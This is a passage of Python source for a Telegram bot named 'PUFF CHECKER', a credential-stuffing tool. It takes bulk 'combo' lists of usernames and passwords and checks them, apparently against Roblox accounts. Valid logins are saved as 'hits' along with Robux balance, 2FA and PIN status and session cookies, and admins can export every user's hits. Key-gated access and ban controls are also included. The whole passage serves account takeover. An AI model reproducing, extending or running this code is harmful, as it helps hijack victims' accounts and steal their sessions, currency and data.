            "📂 *UPLOAD COMBO*\n\nSend a `.txt` file OR paste combos.\n"
            "Format: `username:password` one per line.\n"
            f"Max: `{MAX_COMBO:,}` lines.",
            parse_mode=ParseMode.MARKDOWN,
            reply_markup=back_main_kb(),
        )
    except TelegramError:
        pass

async def handle_combo_message(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    uid = update.effective_user.id
    if not await gate(update, ctx): return
    if uid not in authorized_users: return
    if not ctx.user_data.get("awaiting_combo"): return

    raw = ""
    if update.message.document:
        file_obj = await update.message.document.get_file()
        raw      = (await file_obj.download_as_bytearray()).decode("utf-8", errors="ignore")
    elif update.message.text:
        raw = update.message.text

    if not raw.strip():
        await update.message.reply_text("❌ Empty input."); return

    combos, valid, skipped = _parse_combos(raw)
    sess = _get_session(uid)
    sess.update({
        "combo": combos, "total": valid,
        "hits": [], "dead": 0, "locked": 0, "errors": 0, "checked": 0,
        "session_id": datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S"),
    })
    ctx.user_data["awaiting_combo"] = False
    await update.message.reply_text(
        f"✅ *Combo loaded!*\n\n✔️ Valid: `{valid:,}`\n⏭ Skipped: `{skipped:,}`\n\n"
        "Tap ▶️ *Start Check* to begin.",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=main_menu_kb(uid),
    )

# ══════════════════════════════════════════════════════════════════════════════
# START / STOP CHECK
# ══════════════════════════════════════════════════════════════════════════════
async def cb_start_check(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q   = update.callback_query
    uid = q.from_user.id
    await q.answer()
    if not await gate(update, ctx): return
    if uid not in authorized_users:
        await q.answer("🔑 Not authorized.", show_alert=True); return

    sess = _get_session(uid)
    if sess["running"]:
        await q.answer("⚠️ Check already running.", show_alert=True); return
    if not sess["combo"]:
        await q.answer("📂 No combo loaded. Upload first.", show_alert=True); return

    sess.update({
        "running":    True,
        "stop_flag":  False,
        "start_ts":   _now_ts(),
        "hits":       [],
        "dead":       0,
        "locked":     0,
        "errors":     0,
        "checked":    0,
        "session_id": datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S"),
    })

    sent = await q.message.reply_text(
        _live_ui(sess),
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=_stop_kb(),
    )
    sess["msg_id"]  = sent.message_id
    sess["chat_id"] = sent.chat_id

    asyncio.create_task(
        _checker_engine(ctx.application, uid, sent.chat_id, sent.message_id, sess)
    )

async def cb_stop_check(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q   = update.callback_query
    uid = q.from_user.id
    await q.answer()
    if not await gate(update, ctx): return
    sess = active_sessions.get(uid)
    if sess and sess["running"]:
        sess["stop_flag"] = True
        await q.answer("⏹ Stop signal sent.", show_alert=True)
    else:
        await q.answer("⚠️ No active check.", show_alert=True)

# ══════════════════════════════════════════════════════════════════════════════
# SINGLE CHECK
# ══════════════════════════════════════════════════════════════════════════════
async def cb_single_check_entry(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q   = update.callback_query
    uid = q.from_user.id
    await q.answer()
    if not await gate(update, ctx): return ConversationHandler.END
    if uid not in authorized_users:
        await q.answer("🔑 Not authorized.", show_alert=True)
        return ConversationHandler.END
    try:
        await q.edit_message_text(
            "🎯 *SINGLE CHECK*\n\nSend `username:password` or just `username` (will ask for password):",
            parse_mode=ParseMode.MARKDOWN,
            reply_markup=back_main_kb(),
        )
    except TelegramError:
        pass
    return ST_SINGLE_CHECK_USER

async def handle_single_user(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    text = update.message.text.strip()
    if ":" in text:
        user, _, pwd = text.partition(":")
        ctx.user_data["sc_user"] = user.strip()
        ctx.user_data["sc_pass"] = pwd.strip()
        return await _run_single(update, ctx)
    ctx.user_data["sc_user"] = text
    await update.message.reply_text(f"🔑 Password for `{text}`:", parse_mode=ParseMode.MARKDOWN)
    return ST_SINGLE_CHECK_PASS

async def handle_single_pass(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    ctx.user_data["sc_pass"] = update.message.text.strip()
    return await _run_single(update, ctx)

async def _run_single(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    uid      = update.effective_user.id
    username = ctx.user_data.get("sc_user", "")
    password = ctx.user_data.get("sc_pass", "")

    pending = await update.message.reply_text(
        f"🎯 Checking `{username}` ...", parse_mode=ParseMode.MARKDOWN
    )

    connector = aiohttp.TCPConnector(ssl=False)
    http      = aiohttp.ClientSession(connector=connector)
    try:
        result = await _check_one(http, username, password)
    finally:
        await http.close()
        await connector.close()

    status = result.get("status", "ERROR")
    if status == "HIT":
        text = (
            "✅ *HIT — ACCOUNT VALID*\n"
            "━━━━━━━━━━━━━━━━━━━━━━\n"
            f"👤 User:     `{result.get('username')}`\n"
            f"🔑 Pass:     `{password}`\n"
            f"💰 Robux:   `{result.get('robux', 0)}`\n"
            f"⭐ Premium: `{result.get('premium')}`\n"
            f"🔒 2FA:     `{result.get('2fa')}`\n"
            f"📌 PIN:     `{result.get('pin')}`\n"
            f"📅 Created: `{result.get('created', 'unknown')}`\n"
            f"🚫 Banned:  `{result.get('banned')}`\n"
            "━━━━━━━━━━━━━━━━━━━━━━\n"
            f"`{result.get('cookie', '')[:80]}...`"
        )
        sess = _get_session(uid)
        sess["hits"].append(result)
        _write_hit(uid, sess["session_id"], result)
        async with _state_lock:
            global_stats["total_hits"] += 1
            global_stats["today_hits"] += 1
    elif status == "2FA":
        text = f"🔒 *2FA LOCKED*\n`{username}:{password}`\nAccount valid but 2FA active."
    elif status == "DEAD":
        text = f"❌ *DEAD*\n`{username}:{password}`"
    else:
        text = f"⚠️ *ERROR*\n`{username}:{password}`\n`{result.get('reason','unknown')}`"

    try:
        await pending.edit_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=main_menu_kb(uid))
    except TelegramError:
        await update.message.reply_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=main_menu_kb(uid))

    return ConversationHandler.END

# ══════════════════════════════════════════════════════════════════════════════
# GET HITS
# ══════════════════════════════════════════════════════════════════════════════
async def cb_get_hits(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q   = update.callback_query
    uid = q.from_user.id
    await q.answer()
    if not await gate(update, ctx): return
    if uid not in authorized_users:
        await q.answer("🔑 Not authorized.", show_alert=True); return

    sess = _get_session(uid)
    out  = _out_dir(uid, sess["session_id"]) / "hits.txt"

    if not out.exists() or out.stat().st_size == 0:
        await q.message.reply_text("📭 No hits in current session."); return

    with open(out, "rb") as fh:
        await q.message.reply_document(
            document=fh,
            filename="hits.txt",
            caption=f"✅ {len(sess['hits'])} hit(s) — PUFF CHECKER",
        )

# ══════════════════════════════════════════════════════════════════════════════
# MY STATS
# ══════════════════════════════════════════════════════════════════════════════
async def cb_my_stats(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q   = update.callback_query
    uid = q.from_user.id
    await q.answer()
    if not await gate(update, ctx): return

    sess    = _get_session(uid)
    elapsed = _now_ts() - sess.get("start_ts", _now_ts())
    cpm_avg = int(sess["checked"] / max(elapsed / 60, 0.01)) if sess["checked"] else 0

    text = (
        "📊 *MY SESSION STATS*\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"✅ Hits:     `{len(sess['hits'])}`\n"
        f"❌ Dead:     `{sess['dead']}`\n"
        f"🔒 Locked:  `{sess['locked']}`\n"
        f"⚠️ Errors:   `{sess['errors']}`\n"
        f"📋 Checked: `{sess['checked']}/{sess['total']}`\n"
        f"⚡ CPM avg: `{cpm_avg}`\n"
        f"▶️ Running:  `{sess['running']}`\n"
        "━━━━━━━━━━━━━━━━━━━━━━"
    )
    try:
        await q.edit_message_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=back_main_kb())
    except TelegramError:
        pass

# ══════════════════════════════════════════════════════════════════════════════
# CLEAR SESSION
# ══════════════════════════════════════════════════════════════════════════════
async def cb_clear_session(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q   = update.callback_query
    uid = q.from_user.id
    await q.answer()
    if not await gate(update, ctx): return

    sess = _get_session(uid)
    if sess["running"]:
        sess["stop_flag"] = True
    active_sessions[uid] = _new_session()
    try:
        await q.edit_message_text(
            "🗑 *Session cleared.* Upload a new combo.",
            parse_mode=ParseMode.MARKDOWN,
            reply_markup=main_menu_kb(uid),
        )
    except TelegramError:
        pass

# ══════════════════════════════════════════════════════════════════════════════
# §11  ANNOUNCEMENTS (user side)
# ══════════════════════════════════════════════════════════════════════════════
async def cb_announcements(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q   = update.callback_query
    uid = q.from_user.id
    await q.answer()
    if not await gate(update, ctx): return

    user_seen_announcements[uid] = len(announcement_history)

    if not announcement_history:
        try:
            await q.edit_message_text(
                "📣 *Announcements*\n\nNothing posted yet.",
                parse_mode=ParseMode.MARKDOWN,
                reply_markup=back_main_kb(),
            )
        except TelegramError:
            pass
        return

    recent = announcement_history[-5:][::-1]
    lines  = ["📣 *Latest Announcements*\n"]
    for ann in recent:
        ts = datetime.fromtimestamp(ann["timestamp"], tz=timezone.utc).strftime("%Y-%m-%d %H:%M UTC")
        lines.append(f"🕐 `{ts}`\n{ann['text'][:300]}\n")

    try:
        await q.edit_message_text(
            "\n".join(lines),
            parse_mode=ParseMode.MARKDOWN,
            reply_markup=back_main_kb(),
        )
    except TelegramError:
        pass

# ══════════════════════════════════════════════════════════════════════════════
# HELP
# ══════════════════════════════════════════════════════════════════════════════
async def cb_help(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q = update.callback_query
    await q.answer()
    text = (
        "ℹ️ *PUFF CHECKER — HELP*\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        "📂 *Upload Combo* — .txt file or paste `user:pass`\n"
        "▶️ *Start Check* — Begin bulk check\n"
        "⏹ *Stop Check* — Halt current check\n"
        "🎯 *Single Check* — Check one account\n"
        "📥 *Get Hits* — Download hits.txt\n"
        "📊 *My Stats* — Session statistics\n"
        "🗑 *Clear Session* — Reset everything\n"
        "📣 *Announcements* — View latest posts\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"Workers: `{THREADS}` | Timeout: `{TIMEOUT_S}s` | Max: `{MAX_COMBO:,}`"
    )
    try:
        await q.edit_message_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=back_main_kb())
    except TelegramError:
        pass

# ══════════════════════════════════════════════════════════════════════════════
# §4  ACTIVE USERS
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_active(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True); return

    active = [(uid, s) for uid, s in active_sessions.items() if s.get("running")]
    rows   = []
    for uid, s in active:
        elapsed = _now_ts() - s.get("start_ts", _now_ts())
        rows.append(
            f"🟢 ID:{uid} | Hits:{len(s['hits'])} | "
            f"CPM:{s['cpm']} | {elapsed // 60}m{elapsed % 60:02d}s"
        )
    body = "\n".join(rows) if rows else "🔴 No active checkers."
    text = f"👥 *Active Checkers ({len(active)})*\n━━━━━━━━━━━━━━━━\n{body}"
    try:
        await q.edit_message_text(
            text, parse_mode=ParseMode.MARKDOWN,
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("🔄 Refresh", callback_data="adm_active"),
                 InlineKeyboardButton("🔙 Back",    callback_data="admin_panel")],
            ]),
        )
    except TelegramError:
        pass

# ══════════════════════════════════════════════════════════════════════════════
# §13  GLOBAL STATS
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_gstats(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True); return

    _reset_today_if_needed()
    total_users = len(authorized_users) + len(banned_users)
    text = (
        "📊 *PUFF CHECKER — GLOBAL STATS*\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"Total Users:       `{total_users}`\n"
        f"Authorized:        `{len(authorized_users)}`\n"
        f"Banned:            `{len(banned_users)}`\n"
        f"Active Now:        `{sum(1 for s in active_sessions.values() if s.get('running'))}`\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"All-time Checks:   `{global_stats['total_checks']:,}`\n"
        f"All-time Hits:     `{global_stats['total_hits']:,}`\n"
        f"CPM Peak:          `{global_stats['cpm_peak']:,}`\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"Today Checks:      `{global_stats['today_checks']:,}`\n"
        f"Today Hits:        `{global_stats['today_hits']:,}`\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    )
    try:
        await q.edit_message_text(
            text, parse_mode=ParseMode.MARKDOWN,
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("🔄 Refresh", callback_data="adm_gstats"),
                 InlineKeyboardButton("🔙 Back",    callback_data="admin_panel")],
            ]),
        )
    except TelegramError:
        pass

# ══════════════════════════════════════════════════════════════════════════════
# §5  BAN
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_ban(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True)
        return ConversationHandler.END
    try:
        await q.edit_message_text("🚫 *BAN USER*\n\nSend user ID:", parse_mode=ParseMode.MARKDOWN, reply_markup=back_to_admin_kb())
    except TelegramError:
        pass
    return ST_ADMIN_BAN_ID

async def adm_ban_id(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    try:
        ctx.user_data["ban_target"] = int(update.message.text.strip())
    except ValueError:
        await update.message.reply_text("❌ Invalid ID. Send a number."); return ST_ADMIN_BAN_ID
    await update.message.reply_text("📝 Ban reason (or `skip`):", parse_mode=ParseMode.MARKDOWN)
    return ST_ADMIN_BAN_REASON

async def adm_ban_reason(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    target = ctx.user_data.get("ban_target")
    reason = update.message.text.strip()
    if reason.lower() == "skip": reason = "No reason provided"
    async with _state_lock:
        banned_users[target] = {"reason": reason, "banned_by": update.effective_user.id, "timestamp": _now_ts()}
        authorized_users.discard(target)
        sess = active_sessions.get(target)
        if sess: sess["stop_flag"] = True
    save_banned(); save_auth()
    await _safe_send(ctx.bot, target, "🚫 You have been banned from PUFF CHECKER.")
    await update.message.reply_text(f"✅ User `{target}` banned.\nReason: {reason}", parse_mode=ParseMode.MARKDOWN, reply_markup=admin_menu_kb())
    return ConversationHandler.END

# ══════════════════════════════════════════════════════════════════════════════
# §6  TEMP BAN
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_tempban(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True); return ConversationHandler.END
    try:
        await q.edit_message_text("⏱ *TEMP BAN*\n\nSend user ID:", parse_mode=ParseMode.MARKDOWN, reply_markup=back_to_admin_kb())
    except TelegramError:
        pass
    return ST_ADMIN_TEMPBAN_ID

async def adm_tempban_id(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    try:
        ctx.user_data["tb_target"] = int(update.message.text.strip())
    except ValueError:
        await update.message.reply_text("❌ Invalid ID."); return ST_ADMIN_TEMPBAN_ID
    await update.message.reply_text("⏱ Duration? (e.g. `1h`, `30m`, `7d`):", parse_mode=ParseMode.MARKDOWN)
    return ST_ADMIN_TEMPBAN_DUR

async def adm_tempban_dur(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    secs = parse_duration(update.message.text.strip())
    if not secs:
        await update.message.reply_text("❌ Invalid duration. Use `1h`, `30m`, `7d`."); return ST_ADMIN_TEMPBAN_DUR
    ctx.user_data["tb_secs"] = secs
    await update.message.reply_text("📝 Reason (or `skip`):")
    return ST_ADMIN_TEMPBAN_REASON

async def adm_tempban_reason(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    target  = ctx.user_data.get("tb_target")
    secs    = ctx.user_data.get("tb_secs", 3600)
    reason  = update.message.text.strip()
    if reason.lower() == "skip": reason = "No reason provided"
    expires = _now_ts() + secs
    async with _state_lock:
        temp_bans[target] = {"expires_at": expires, "reason": reason, "banned_by": update.effective_user.id}
        sess = active_sessions.get(target)
        if sess: sess["stop_flag"] = True
    save_temp_bans()
    dt = datetime.fromtimestamp(expires, tz=timezone.utc).strftime("%Y-%m-%d %H:%M UTC")
    await _safe_send(ctx.bot, target, f"⏱ You are temporarily banned. Expires: {dt}")
    await update.message.reply_text(f"✅ User `{target}` temp-banned until {dt}.", parse_mode=ParseMode.MARKDOWN, reply_markup=admin_menu_kb())
    return ConversationHandler.END

# ══════════════════════════════════════════════════════════════════════════════
# §7  UNBAN
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_unban(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True); return ConversationHandler.END
    try:
        await q.edit_message_text("✅ *UNBAN*\n\nSend user ID:", parse_mode=ParseMode.MARKDOWN, reply_markup=back_to_admin_kb())
    except TelegramError:
        pass
    return ST_ADMIN_UNBAN_ID

async def adm_unban_id(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    try:
        target = int(update.message.text.strip())
    except ValueError:
        await update.message.reply_text("❌ Invalid ID."); return ST_ADMIN_UNBAN_ID
    async with _state_lock:
        banned_users.pop(target, None)
        temp_bans.pop(target, None)
    save_banned(); save_temp_bans()
    await update.message.reply_text(f"✅ User `{target}` unbanned. Must re-enter key.", parse_mode=ParseMode.MARKDOWN, reply_markup=admin_menu_kb())
    return ConversationHandler.END

# ══════════════════════════════════════════════════════════════════════════════
# §8  DEAUTH
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_deauth(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True); return ConversationHandler.END
    try:
        await q.edit_message_text("🔓 *DEAUTH*\n\nSend user ID:", parse_mode=ParseMode.MARKDOWN, reply_markup=back_to_admin_kb())
    except TelegramError:
        pass
    return ST_ADMIN_DEAUTH_ID

async def adm_deauth_id(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    try:
        target = int(update.message.text.strip())
    except ValueError:
        await update.message.reply_text("❌ Invalid ID."); return ST_ADMIN_DEAUTH_ID
    async with _state_lock:
        authorized_users.discard(target)
    save_auth()
    await update.message.reply_text(f"✅ User `{target}` deauthed — not banned, must re-key.", parse_mode=ParseMode.MARKDOWN, reply_markup=admin_menu_kb())
    return ConversationHandler.END

# ══════════════════════════════════════════════════════════════════════════════
# §9  USER LIST
# ══════════════════════════════════════════════════════════════════════════════
PAGE_SIZE = 10

def _build_user_list_page(page: int, filt: str) -> tuple[str, InlineKeyboardMarkup]:
    all_ids = set(authorized_users) | set(banned_users) | set(temp_bans)
    rows    = []
    for uid in sorted(all_ids):
        if filt == "active"     and not active_sessions.get(uid, {}).get("running"): continue
        if filt == "banned"     and uid not in banned_users:                         continue
        if filt == "authorized" and uid not in authorized_users:                     continue
        status = ("🔴 Banned"  if uid in banned_users  else
                  "⏱ Temp"    if uid in temp_bans      else
                  "🟢 Active"  if active_sessions.get(uid, {}).get("running") else
                  "🔵 Auth")
        rows.append(f"`{uid}` | {status}")

    total = len(rows)
    pages = max(1, (total + PAGE_SIZE - 1) // PAGE_SIZE)
    page  = max(0, min(page, pages - 1))
    chunk = rows[page * PAGE_SIZE:(page + 1) * PAGE_SIZE]
    body  = "\n".join(chunk) if chunk else "No users."
    text  = f"📋 *User List* (p{page+1}/{pages}) [{filt}]\n━━━━━━━━━━━━━━━━\n{body}"

    nav = []
    if page > 0:         nav.append(InlineKeyboardButton("◀️", callback_data=f"adm_ul_{page-1}_{filt}"))
    if page < pages - 1: nav.append(InlineKeyboardButton("▶️", callback_data=f"adm_ul_{page+1}_{filt}"))

    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("All",        callback_data="adm_ul_0_all"),
         InlineKeyboardButton("Active",     callback_data="adm_ul_0_active"),
         InlineKeyboardButton("Banned",     callback_data="adm_ul_0_banned"),
         InlineKeyboardButton("Auth",       callback_data="adm_ul_0_authorized")],
        nav,
        [InlineKeyboardButton("🔙 Back", callback_data="admin_panel")],
    ])
    return text, kb

async def cb_adm_userlist(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True); return

    # callback_data: adm_ul_{page}_{filter}
    parts = q.data.split("_")   # ['adm', 'ul', page, filter]
    page  = int(parts[2]) if len(parts) > 2 else 0
    filt  = parts[3]             if len(parts) > 3 else "all"
    text, kb = _build_user_list_page(page, filt)
    try:
        await q.edit_message_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=kb)
    except TelegramError:
        pass

# ══════════════════════════════════════════════════════════════════════════════
# §10  USER INFO
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_userinfo(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True); return ConversationHandler.END
    try:
        await q.edit_message_text("🕵️ *USER INFO*\n\nSend user ID:", parse_mode=ParseMode.MARKDOWN, reply_markup=back_to_admin_kb())
    except TelegramError:
        pass
    return ST_ADMIN_USERINFO_ID

async def adm_userinfo_id(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    try:
        target = int(update.message.text.strip())
    except ValueError:
        await update.message.reply_text("❌ Invalid ID."); return ST_ADMIN_USERINFO_ID

    sess       = active_sessions.get(target, {})
    ban_entry  = banned_users.get(target)
    tban_entry = temp_bans.get(target)
    tban_str   = "None"
    if tban_entry:
        dt = datetime.fromtimestamp(tban_entry["expires_at"], tz=timezone.utc).strftime("%Y-%m-%d %H:%M UTC")
        tban_str = f"Until {dt}"
    status = ("🔴 Banned"      if ban_entry  else
              "⏱ Temp Banned"  if tban_entry else
              "🟢 Authorized"  if target in authorized_users else "⚪ Unknown")

    text = (
        f"👤 *User Info — `{target}`*\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"Status:       {status}\n"
        f"Key Attempts: `{key_attempts.get(target, 0)}`\n"
        f"Active Now:   `{'▶️ Yes — ' + str(len(sess.get('combo', []))) + ' left' if sess.get('running') else '⏹ No'}`\n"
        f"Session Hits: `{len(sess.get('hits', []))}`\n"
        f"Temp Ban:     `{tban_str}`\n"
        f"Ban Reason:   `{ban_entry.get('reason', 'N/A') if ban_entry else 'N/A'}`\n"
        "━━━━━━━━━━━━━━━━━━━━━━"
    )
    await update.message.reply_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=admin_menu_kb())
    return ConversationHandler.END

# ══════════════════════════════════════════════════════════════════════════════
# §11  ADMIN ANNOUNCE
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_announce(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True); return ConversationHandler.END
    try:
        await q.edit_message_text(
            "📣 *ANNOUNCE*\n\nSend message (text, photo+caption, or video+caption):",
            parse_mode=ParseMode.MARKDOWN,
            reply_markup=back_to_admin_kb(),
        )
    except TelegramError:
        pass
    return ST_ADMIN_ANNOUNCE

async def adm_announce_receive(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    msg = update.message
    if msg.photo:
        ctx.user_data.update({"ann_type": "photo", "ann_media_id": msg.photo[-1].file_id, "ann_text": msg.caption or ""})
    elif msg.video:
        ctx.user_data.update({"ann_type": "video", "ann_media_id": msg.video.file_id, "ann_text": msg.caption or ""})
    else:
        ctx.user_data.update({"ann_type": "text",  "ann_media_id": None, "ann_text": msg.text or ""})

    preview = ctx.user_data["ann_text"][:300]
    await msg.reply_text(
        f"📣 *Preview:*\n\n{preview}\n\nSend to all users?",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=confirm_kb("adm_announce_confirm"),
    )
    return ST_ADMIN_ANNOUNCE_CONFIRM

async def cb_adm_announce_confirm(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()

    ann = {
        "id":         len(announcement_history) + 1,
        "text":       ctx.user_data.get("ann_text", ""),
        "media_type": ctx.user_data.get("ann_type", "text"),
        "media_id":   ctx.user_data.get("ann_media_id"),
        "sent_by":    q.from_user.id,
        "timestamp":  _now_ts(),
    }
    announcement_history.append(ann)
    save_announces()

    sent_ok, failed = 0, 0
    for uid in list(authorized_users):
        try:
            if ann["media_type"] == "photo":
                await ctx.bot.send_photo(uid, ann["media_id"], caption=ann["text"])
            elif ann["media_type"] == "video":
                await ctx.bot.send_video(uid, ann["media_id"], caption=ann["text"])
            else:
                await ctx.bot.send_message(uid, f"📣 *Announcement*\n\n{ann['text']}", parse_mode=ParseMode.MARKDOWN)
            sent_ok += 1
        except TelegramError:
            failed += 1

    try:
        await q.edit_message_text(
            f"📣 Sent to `{sent_ok}` users. Failed: `{failed}`",
            parse_mode=ParseMode.MARKDOWN,
            reply_markup=admin_menu_kb(),
        )
    except TelegramError:
        pass
    return ConversationHandler.END

# ══════════════════════════════════════════════════════════════════════════════
# §12  CHECK LOGS
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_logs(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True); return

    parts = q.data.split("_")   # adm_logs_{page}
    page  = int(parts[2]) if len(parts) > 2 else 0

    all_logs = sorted(LOGS_DIR.rglob("*.json"), key=lambda p: p.stat().st_mtime, reverse=True)
    total  = len(all_logs)
    pages  = max(1, (total + PAGE_SIZE - 1) // PAGE_SIZE)
    page   = max(0, min(page, pages - 1))
    chunk  = all_logs[page * PAGE_SIZE:(page + 1) * PAGE_SIZE]

    rows = []
    for lf in chunk:
        try:
            d = json.loads(lf.read_text())
            rows.append(f"UID:{d.get('user_id')} Hits:{d.get('hits')} Dead:{d.get('dead')} CPM:{d.get('cpm_avg')}")
        except Exception:
            rows.append(str(lf.name))

    body = "\n".join(rows) if rows else "No logs."
    text = f"📜 *Logs* (p{page+1}/{pages})\n━━━━━━━━━━━━━━━━\n`{body}`"

    nav = []
    if page > 0:         nav.append(InlineKeyboardButton("◀️", callback_data=f"adm_logs_{page-1}"))
    if page < pages - 1: nav.append(InlineKeyboardButton("▶️", callback_data=f"adm_logs_{page+1}"))

    try:
        await q.edit_message_text(
            text, parse_mode=ParseMode.MARKDOWN,
            reply_markup=InlineKeyboardMarkup([nav, [InlineKeyboardButton("🔙 Back", callback_data="admin_panel")]]),
        )
    except TelegramError:
        pass

# ══════════════════════════════════════════════════════════════════════════════
# §14  REGEN KEY
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_regenkey(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True); return ConversationHandler.END
    try:
        await q.edit_message_text("🔑 *REGEN KEY*\n\nSend new key (plaintext — will be hashed):", parse_mode=ParseMode.MARKDOWN, reply_markup=back_to_admin_kb())
    except TelegramError:
        pass
    return ST_ADMIN_REGEN_KEY

async def adm_regenkey_receive(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    global runtime_key_hash
    new_hash         = sha256(update.message.text.strip())
    runtime_key_hash = new_hash
    _atomic_write(CONFIG_FILE, {"KEY_HASH": new_hash})
    async with _state_lock:
        authorized_users.clear()
    save_auth()
    await update.message.reply_text(
        f"✅ Key updated. All users deauthed.\nNew hash: `{new_hash}`",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=admin_menu_kb(),
    )
    return ConversationHandler.END

# ══════════════════════════════════════════════════════════════════════════════
# §15  EXPORT ALL HITS
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_exporthits(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True); return

    all_lines: list[str] = []
    for hf in OUTPUT_PATH.rglob("hits.txt"):
        try:
            all_lines.extend(hf.read_text(encoding="utf-8").splitlines())
        except Exception:
            pass

    if not all_lines:
        await q.message.reply_text("📭 No hits found."); return

    ts       = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
    out_path = Path(f"all_hits_{ts}.txt")
    out_path.write_text("\n".join(all_lines), encoding="utf-8")

    with open(out_path, "rb") as fh:
        await q.message.reply_document(
            document=fh,
            filename=out_path.name,
            caption=f"💾 All hits — {len(all_lines)} lines",
        )
    out_path.unlink(missing_ok=True)

# ══════════════════════════════════════════════════════════════════════════════
# §16  SHUTDOWN / RESTART
# ══════════════════════════════════════════════════════════════════════════════
async def cb_adm_shutdown(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True); return ConversationHandler.END
    try:
        await q.edit_message_text("🛑 *SHUTDOWN BOT*\n\nAre you sure?", parse_mode=ParseMode.MARKDOWN, reply_markup=confirm_kb("adm_shutdown_confirm"))
    except TelegramError:
        pass
    return ST_ADMIN_SHUTDOWN_CONFIRM

